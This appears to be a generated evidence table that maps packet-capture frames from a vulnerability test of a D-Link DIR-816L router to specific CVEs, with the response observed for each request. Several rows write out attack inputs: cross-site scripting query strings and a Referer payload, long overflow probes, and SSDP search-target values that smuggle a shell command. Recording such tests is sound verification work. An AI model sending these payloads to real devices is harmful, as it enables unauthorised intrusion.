# pcap 帧号 ↔ CVE 对应表

由 `tools/pcap_map.py` 从 `evidence/CVE-batch-dir816l.pcap` 生成。

| 帧 | 请求 | 对应 CVE | 说明 |
|---|---|---|---|
| 4 | `/webaccess/folder_view.php` | CVE-2022-28955 | no Cookie header; server still returns the page (响应帧 24 → 200) |
| 30 | `/webaccess/category_view.php` | CVE-2022-28955 | no Cookie header; server still returns the page (响应帧 40 → 200) |
| 46 | `/getcfg.php?SERVICES=DEVICE.ACCOUNT` | CVE-2020-15894 | negative: getcfg refuses (5002 body says Not authorized) (响应帧 52 → 200) |
| 58 | `/webinc/js/info.php?RESULT=%22%3Balert%28document.cookie%29%3B//` | CVE-2020-15895 | RESULT carries a quote that closes the JS string (响应帧 64 → 200) |
| 70 | `/webinc/js/info.php?RESULT=x&REASON=ERR_REQ_TOO_LONG` | CVE-2020-25786 | Referer header carries the XSS payload into href="" (Referer: "><script>alert(1)</script>; 响应帧 76 → 200) |
| 82 | `/mydlink/dnssqlog` | CVE-2019-7642 | negative: mydlink log endpoints are 404 (响应帧 86 → 404 / 110 B) |
| 92 | `/mydlink/loginlog` | CVE-2019-7642 | negative: mydlink log endpoints are 404 (响应帧 96 → 404 / 110 B) |
| 102 | `/goform/dnssqlog` | CVE-2019-7642 | negative: goform log endpoints are 404 (响应帧 106 → 404 / 110 B) |
| 112 | `/mydlink/form_login` | CVE-2019-7642 | negative: exists but answers 200 + a 162 B 'SYNTAX ERROR', not a log (响应帧 118 → 200) |
| 126 | `/hedwig.cgi` | CVE-2015-5999 | state-changing endpoint accepts a request with no CSRF token (该连接无 HTTP 响应帧) |
| 140 | `/pigwidgeon.cgi` | CVE-2015-5999 | state-changing endpoint accepts a request with no CSRF token (响应帧 144 → 200) |
| 151 | `/upnp/ssdpcgi` | CVE-2025-7836 | ssdpcgi over HTTP: handler runs but the real path is UDP 1900 (响应帧 155 → 500 / 76 B) |
| 161 | `/soap.cgi` | CVE-2025-9727 | negative: no soap.cgi in 2.06b01, doc root answers with index (响应帧 185 → 200) |
| 191 | `/soap.cgi` | CVE-2025-9727 | negative: no soap.cgi in 2.06b01, doc root answers with index (响应帧 215 → 200) |
| 221 | `/gena.cgi` | CVE-2025-13189 | negative: no gena.cgi in 2.06b01 (响应帧 247 → 200) |
| 253 | `/authentication.cgi?Password=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA` | CVE-2025-13188 | negative: Password is not the strcpy source in this build (响应帧 259 → 200) |
| 265 | `/portal/__ajax_explorer.sgi?en=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA` | CVE-2025-13190 | negative: en parameter does not reach a copy (该连接无 HTTP 响应帧) |

## SSDP (udp/1900)

| 帧 | 源端口 | ST 字段 | 对应 CVE |
|---|---|---|---|
| 147 | 41990 | `urn:x;echo CVE202015893>/dev/console;#` (MX 1) | CVE-2020-15893 poc/suite.py 该用例本身发出的注入包；ST 带 shell 元字符即注入面，但设备侧未观察到执行 |
| 272 | 56444 | `urn:schemas-upnp-org:device:InternetGatewayDevice:1` (MX 2) | CVE-2020-15893 对照组：合法 ST，用于证明上面两帧是攻击者构造的，不是设备自发 |
| 274 | 36098 | `urn:x;echo CVE202015893PWNED>/dev/console;#` (MX 2) | CVE-2020-15893 capture.sh 额外补发的注入探针；ST 带 shell 元字符即注入面，但设备侧未观察到执行 |

